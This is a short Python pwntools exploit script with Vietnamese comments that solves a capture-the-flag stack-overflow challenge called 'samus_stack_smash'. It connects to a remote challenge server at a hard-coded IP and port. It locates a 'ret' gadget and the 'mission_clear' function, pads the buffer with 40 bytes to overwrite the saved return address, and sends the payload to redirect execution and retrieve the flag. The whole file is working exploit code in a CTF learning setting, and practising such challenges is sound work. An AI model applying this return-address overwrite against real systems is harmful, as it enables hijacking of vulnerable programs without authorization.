from pwn import *

# Thiết lập môi trường và cấu trúc file nhị phân
exe = ELF('./samus_stack_smash')

# Khởi chạy tiến trình (Thay bằng remote('IP', PORT) nếu đánh giải online)
# io = process(exe.path)
io = remote('165.227.202.106', 1337)

# 1. Tìm địa chỉ của hàm cần nhảy tới (mission_clear)
mission_clear_addr = exe.symbols['mission_clear']
log.info(f"Target (mission_clear) address: {hex(mission_clear_addr)}")


# Tìm địa chỉ của một lệnh 'ret' trong file nhị phân
# ROP(exe).find_gadget(['ret'])[0] sẽ tự động tìm cho bạn
ret_gadget = ROP(exe).find_gadget(['ret'])[0]

log.info(f"Ret gadget address: {hex(ret_gadget)}")
log.info(f"Target (mission_clear) address: {hex(mission_clear_addr)}")

# 2. Xây dựng Payload
# Kích thước buffer (32) + Saved RBP (8) = 40 bytes kí tự bất kỳ (ví dụ 'A')
offset = 40
payload = b"A" * offset

# Ghi đè Return Address bằng địa chỉ của mission_clear
# p64() dùng để biến địa chỉ số thành chuỗi 8 bytes theo chuẩn Little-Endian
payload += p64(ret_gadget)
payload += p64(mission_clear_addr)

# 3. Gửi payload lên ứng dụng khi gặp dấu nhắc lệnh "> "
io.sendlineafter(b"> ", payload)

# 4. Nhận lại flag từ stream kết quả
io.interactive()